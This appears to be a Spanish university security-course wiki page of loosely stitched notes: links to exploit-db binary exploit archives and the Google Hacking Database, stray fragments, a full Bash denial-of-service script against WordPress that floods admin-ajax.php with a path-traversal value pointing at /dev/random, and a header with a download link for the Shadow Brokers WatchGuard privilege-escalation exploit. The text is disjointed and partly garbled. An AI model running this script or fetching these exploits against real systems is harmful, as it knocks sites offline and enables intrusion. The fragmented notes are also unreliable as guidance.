Welcome to the SEGURIDAD-INFORMATICA-universidad-unicafam wiki!
Kaly Linux:

exploit bases de datos php:

offensive-security/exploit-database-bin-sploits/raw/master/sploits/5622.tar.bz2

--echo "Te hackeo.html

https://www.exploit-db.com/google-hacking-database/

"PANOTICLIK"
traceroute localhost 127.0.0.1





The following Bash script can be used to trigger the denial of service condition.

#!/bin/bash
target="http://<target>"
username="subscriber"
password="password"
cookiejar=$(mktemp)
   
# login
curl --cookie-jar "$cookiejar" \
   --data "log=$username&pwd=$password&wp-submit=Log+In&redirect_to=%2f&testcookie=1" \
   "$target/wp-login.php" \
   >/dev/null 2>&1
   
# exhaust apache
for i in `seq 1 1000`
   do
      curl --cookie "$cookiejar" \
      --data "plugin=../../../../../../../../../../dev/random&action=update-plugin" \
      "$target/wp-admin/admin-ajax.php" \
      >/dev/null 2>&1 &
done
   
rm "$cookiejar"











# Exploit Title: WatchGuard Firewalls - ifconfig Privilege Escalation (ESCALATEPLOWMAN)
# Date: 19-08-2016
# Exploit Author: Shadow Brokers
# Vendor Homepage: http://www.watchguard.com/

 
Full Exploit:
https://github.com/offensive-security/exploit-database-bin-sploits/raw/master/sploits/40270.zip